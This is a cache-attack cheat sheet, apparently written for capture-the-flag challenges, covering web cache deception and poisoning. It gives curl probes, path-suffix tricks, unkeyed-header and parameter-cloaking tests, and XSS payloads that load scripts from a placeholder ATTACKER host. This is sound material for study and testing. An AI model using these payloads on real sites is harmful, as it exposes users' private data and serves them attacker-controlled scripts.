# Cache

Web cache attacks abuse shared caches (CDNs, reverse proxies, and framework caches) that store a response for one user and serve it to another. The two main bugs are:

- **Cache deception:** the cache stores a victim's private response and the attacker fetches it.
- **Cache poisoning:** the attacker stores a malicious response that victims later receive.

Use this page when response headers mention a cache or when content changes depending on headers, cookies, file extensions, or query parameters.

## Check Headers

Request the same path twice and inspect cache status, age, and variation headers:

```bash
curl -si 'http://HOST/path'
curl -si 'http://HOST/path'
curl -si 'http://HOST/path?cb=1'
curl -si 'http://HOST/path' -H 'Cache-Control: no-cache'
```

Look for:

```http
Age: 42
Cache-Control: public, max-age=600
X-Cache: HIT
X-Cache-Hits: 1
CF-Cache-Status: HIT
X-Varnish: 123456
X-Served-By: cache-iad-1234
X-Proxy-Cache: HIT
X-Akamai-Request-ID: 123456
Vary: Accept-Encoding
```

`Age` increasing or `X-Cache: HIT` on the second request confirms a shared cache. Compare responses with and without cookies and with different headers to see what is part of the cache key.

Use a harmless test path or unique query parameter while probing. Poisoning a real path can affect other users or break the challenge.

## Cache Key Basics

A cache key commonly includes:

```text
scheme
host
path
query string (sometimes normalized or ignored)
HTTP method
Accept-Encoding
selected headers named in Vary
```

Anything reflected in the response that is *not* part of the cache key is a poisoning candidate. Anything private stored under a key an attacker can request is a deception candidate.

Check `Vary` carefully:

```http
Vary: Accept-Encoding, Accept-Language, Cookie
```

If the response changes based on a header but `Vary` does not list it, test whether that header is unkeyed.

## Web Cache Deception

Use when an authenticated page returns private HTML/JSON, and a path suffix tricks the cache into treating it as a static file while the origin still routes it to the private endpoint.

Try path variants:

```text
/profile/nonexistent.css
/profile%2fnonexistent.css
/profile%252fnonexistent.css
/profile;foo.css
/profile/..;/foo.css
/profile/..%2ffoo.css
/profile;foo.js
/api/me/avatar.png
/api/me/nonexistent.js
/api/me%2favatar.png
/account/settings.css
```

Other common suffixes:

```text
.css
.js
.png
.jpg
.ico
.svg
.woff2
```

Workflow:

1. With your session cookie, request the normal private endpoint (`/profile` or `/api/me`). Save the private markers (username, email, token, balance, flag).
2. Request the same endpoint with each suffix while authenticated.
3. Look for a response that still contains private data and has cache headers (`X-Cache`, `Cache-Control`, `Age`).
4. Fetch the exact same URL again without cookies or in a separate clean client.
5. If the private response comes back without authentication, the cache stored it.

```bash
# Authenticated request that may populate the cache
curl -si 'http://HOST/profile/nonexistent.css' -H 'Cookie: session=COOKIE'

# Unauthenticated fetch of the cached response
curl -si 'http://HOST/profile/nonexistent.css'
```

In bot challenges, make the victim visit the crafted URL first, then fetch it yourself without cookies.

## Poison Host

Host-header and forwarded-host poisoning works when the application builds absolute URLs from the request host and the cache does not key on that header.

```bash
curl -si 'http://HOST/page' -H 'X-Forwarded-Host: ATTACKER'
curl -si 'http://HOST/page' -H 'X-Host: ATTACKER'
curl -si 'http://HOST/page' -H 'Forwarded: host=ATTACKER'
curl -si 'http://HOST/page' -H 'X-Forwarded-Server: ATTACKER'
```

If the response includes `ATTACKER`, request the same URL without the header and check whether the poisoned version came from cache.

Targets in the response:

```html
<script src="https://ATTACKER/app.js"></script>
<link rel="stylesheet" href="https://ATTACKER/style.css">
<link rel="canonical" href="https://ATTACKER/">
<meta property="og:url" content="https://ATTACKER/">
```

Also check:

- Redirect `Location` headers
- Password reset links and email verification URLs
- JSON API responses containing absolute URLs
- Error pages and debug pages
- CORS headers generated from `Origin` or forwarded host

If the host is used in a password-reset link, request a reset with the poisoned host and inspect the link sent to the victim. If the response itself is cached, a victim who visits the cached URL may receive the poisoned link instead.

## Unkeyed Headers

Try one header at a time on a cacheable path. A header is unkeyed when changing it changes the response but the cache still serves that response to requests without the header.

Candidate headers:

```http
X-Forwarded-Host: ATTACKER
X-Forwarded-Scheme: http
X-Forwarded-Port: 80
X-Forwarded-Server: ATTACKER
X-Forwarded-Prefix: /admin
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Host: ATTACKER
X-Original-URL: /admin
X-Rewrite-URL: /admin
Forwarded: host=ATTACKER;proto=http;for=127.0.0.1
X-HTTP-Method-Override: POST
```

Probe with a response marker:

```bash
curl -s 'http://HOST/page?cb=1' -H 'X-Forwarded-Host: ATTACKER' | grep -i ATTACKER
curl -si 'http://HOST/page?cb=1' -H 'X-Forwarded-Host: ATTACKER'
curl -si 'http://HOST/page?cb=1'
```

`X-Forwarded-Scheme: http` is useful for probing redirect behavior and absolute URL generation:

```bash
curl -si 'http://HOST/page?cb=1' -H 'X-Forwarded-Scheme: http'
curl -si 'http://HOST/page?cb=1' -H 'X-Forwarded-Scheme: http' -H 'X-Forwarded-Host: ATTACKER'
```

Also test common framework and proxy headers:

```http
X-Original-Host: ATTACKER
X-Forwarded-Proto: http
X-Url-Scheme: http
X-Forwarded-Uri: /admin
X-Forwarded-Path: /admin
```

## Unkeyed Query

When a query parameter is reflected on the page but excluded from the cache key, the malicious value can be cached on a clean-looking URL.

```text
/page?cb=1
/page?utm_content=<script src=https://ATTACKER/x.js></script>
/page?next=https://ATTACKER/
/page?lang=en
```

Detect whether query parameters are ignored by the cache key:

```bash
curl -si 'http://HOST/page?utm_content=MARKER_ONE'
curl -si 'http://HOST/page?utm_content=MARKER_TWO'
```

If the second response still contains `MARKER_ONE` with a cache hit, the parameter is unkeyed. The same idea applies to `utm_*`, `fbclid`, `gclid`, tracking parameters, and parameters stripped by the front end.

Common payload shapes:

```html
<script src=https://ATTACKER/x.js></script>
<link rel="stylesheet" href="https://ATTACKER/x.css">
<img src="https://ATTACKER/leak.png">
```

If the value is inserted into an attribute, close the attribute first:

```html
" onmouseover="alert(1)
"><script src=https://ATTACKER/x.js></script>
```

## Parameter Cloaking

Cloaking relies on the cache and origin parsing a request differently, so the cache sees a benign parameter while the origin sees the malicious one.

```text
/page?x=1&utm_content=evil
/page?x=1;utm_content=evil
/page?x=1%26utm_content=evil
/page?x=1%3Futm_content=evil
/page?x=1&utm_content=evil#fragment
/page?utm_content=evil&x=1
```

Also test duplicate parameters and separators:

```text
/page?x=1&x=<script>alert(1)</script>
/page?x=1&x=2
/page?x[]=1&x[]=2
/page?x=1%00&utm_content=evil
```

The cache may normalize `%26` or `;` into a separator, or the backend may parse the second value while the cache parses only the first.

## Cache Key Probes

Compare cache status across headers and path forms:

```bash
curl -si 'http://HOST/a?x=1' -H 'Accept-Encoding: gzip'
curl -si 'http://HOST/a?x=2' -H 'Accept-Encoding: gzip'
curl -si 'http://HOST/a?x=1' -H 'X-Forwarded-Scheme: http'
curl -si 'http://HOST/a?x=1' -H 'Origin: https://ATTACKER'
curl -si 'http://HOST/a?x=1' -H 'Cookie: x=1'
curl -si 'http://HOST/a?x=1' -H 'Accept-Language: en'
```

Path normalization probes:

```text
/page
/page/
//page
/./page
/%2e/page
/page%20
/page?
/page?x=1
/page?x=1&x=2
/page;foo
/page.json
/page%00.css
/PAGE
```

Why they matter:

- The cache may normalize a path differently from the origin, so a malicious request populates a clean key or a private response is cached under a public key.
- Different encodings of `/`, `?`, `#`, `;`, and `.` can produce different cache keys while routing to the same backend route.
- `Vary` may list a header while the cache ignores it, or list nothing while the backend varies.

## Method And Body Probes

Some caches key only on the URL and method while forwarding a GET body or method override:

```bash
curl -si -X GET 'http://HOST/page?cb=1' --data 'x=MARKER'
curl -si -X POST 'http://HOST/page?cb=1' -H 'X-HTTP-Method-Override: GET' -d 'x=MARKER'
curl -si -I 'http://HOST/page?cb=1'
```

If a body or override changes the response but the cached result is served to a normal GET, test whether it can store a script, redirect, or reflected payload.

## Exploit Workflow

1. Identify the cache and what it keys on (`Cache-Control`, `Age`, `X-Cache`, `Vary`).
2. Find a reflected or security-sensitive value (host, query parameter, header, path suffix).
3. Determine whether the value is unkeyed and whether it reaches an exploitable sink (HTML, script `src`, redirect, `Location`, CORS header, canonical link).
4. Store the malicious response with the poisoned request, then confirm it with a clean request to the exact same cache key.
5. For deception, authenticate as the victim, populate a static-looking path, and fetch it unauthenticated.
6. Avoid poisoning real traffic outside the challenge scope; use a test path and cache-busting parameter while validating.

## Tools

- Burp Suite **Param Miner** extension for finding unkeyed headers and parameters
- Burp Suite **Web Cache Deception** extension and manual Repeater requests
- `curl -si` for header and cache-status comparisons
- Compare responses in a clean browser profile or with cookies removed

## References

- [PortSwigger: Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [PortSwigger: Web cache deception](https://portswigger.net/web-security/web-cache-deception)
- [PortSwigger: Exploiting cache design flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws)
- [HackTricks: Web Cache Deception](https://book.hacktricks.wiki/en/pentesting-web/cache-deception.html)
- [PayloadsAllTheThings: Web Cache Poisoning](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Cache%20Poisoning)
